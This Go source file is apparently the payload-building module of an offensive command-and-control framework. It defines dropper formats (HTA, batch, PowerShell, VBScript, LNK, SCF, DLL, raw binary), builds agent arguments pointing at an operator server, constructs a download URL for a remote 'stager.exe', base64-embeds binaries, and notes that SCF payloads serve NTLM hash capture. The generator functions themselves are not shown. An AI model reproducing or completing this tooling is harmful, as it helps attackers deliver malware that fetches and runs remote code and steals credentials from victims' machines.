package payload

import (
	"encoding/base64"
	"fmt"
	"os"
	"strings"
)

type PayloadType string

const (
	TypeHTA PayloadType = "hta"
	TypeBAT PayloadType = "bat"
	TypePS1 PayloadType = "ps1"
	TypeVBS PayloadType = "vbs"
	TypeLNK PayloadType = "lnk"
	TypeSCF PayloadType = "scf"
	TypeDLL PayloadType = "dll"
	TypeBIN PayloadType = "bin"
)

func ValidTypes() []PayloadType {
	return []PayloadType{TypeHTA, TypeBAT, TypePS1, TypeVBS, TypeLNK, TypeSCF, TypeDLL, TypeBIN}
}

type Config struct {
	Type        PayloadType
	Server      string
	Fingerprint string
	Transport   string
	NoTLS       bool
	Callback    string
	Download    string
	Embed       string
	Stager      string
	Output      string
	DLLName     string
}

func Generate(cfg Config) ([]byte, error) {
	if err := validateConfig(cfg); err != nil {
		return nil, err
	}
	switch cfg.Type {
	case TypeHTA:
		return generateHTA(cfg)
	case TypeBAT:
		return generateBAT(cfg)
	case TypePS1:
		return generatePS1(cfg)
	case TypeVBS:
		return generateVBS(cfg)
	case TypeLNK:
		return generateLNK(cfg)
	case TypeSCF:
		return generateSCF(cfg)
	case TypeDLL:
		return generateDLL(cfg)
	case TypeBIN:
		return generateBIN(cfg)
	default:
		return nil, fmt.Errorf("unsupported payload type: %q (valid: %s)", cfg.Type, formatValidTypes())
	}
}

func validateConfig(cfg Config) error {
	switch cfg.Type {
	case TypeSCF:
		if cfg.Callback == "" {
			return fmt.Errorf("--callback is required for SCF payloads (IP[:port] for NTLM hash capture)")
		}
	case TypeLNK:
		if cfg.Server == "" && cfg.Callback == "" {
			return fmt.Errorf("--server or --callback is required for LNK payloads")
		}
	case TypeDLL:
		if cfg.Server == "" && cfg.Embed == "" {
			return fmt.Errorf("--server or --embed is required for DLL payloads")
		}
	case TypeBIN:
		if cfg.Server == "" && cfg.Embed == "" {
			return fmt.Errorf("--server or --embed is required for BIN payloads")
		}
	default:
		if cfg.Server == "" {
			return fmt.Errorf("--server is required for %s payloads", cfg.Type)
		}
	}
	if cfg.Embed != "" && cfg.Stager != "" {
		return fmt.Errorf("cannot use both --embed and --stager")
	}
	if cfg.Embed != "" {
		if _, err := os.Stat(cfg.Embed); err != nil {
			return fmt.Errorf("embed file not found: %s", cfg.Embed)
		}
	}
	if cfg.Stager != "" {
		if _, err := os.Stat(cfg.Stager); err != nil {
			return fmt.Errorf("stager file not found: %s", cfg.Stager)
		}
	}
	return nil
}

func buildAgentArgs(cfg Config) string {
	parts := []string{cfg.Server}
	if cfg.Fingerprint != "" {
		parts = append(parts, "-fp", cfg.Fingerprint)
	}
	if cfg.NoTLS {
		parts = append(parts, "-no-tls")
	}
	if cfg.Transport != "" && cfg.Transport != "raw" {
		parts = append(parts, "-t", cfg.Transport)
	}
	return strings.Join(parts, " ")
}

func downloadURL(cfg Config) string {
	if cfg.Download != "" {
		return cfg.Download
	}
	host := cfg.Server
	if idx := strings.LastIndex(cfg.Server, ":"); idx != -1 {
		host = cfg.Server[:idx]
	}
	return fmt.Sprintf("http://%s/stager.exe", host)
}

func loadEmbeddedBinary(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", fmt.Errorf("read embed file: %w", err)
	}
	return base64.StdEncoding.EncodeToString(data), nil
}

func formatValidTypes() string {
	names := make([]string, len(ValidTypes()))
	for i, t := range ValidTypes() {
		names[i] = string(t)
	}
	return strings.Join(names, ", ")
}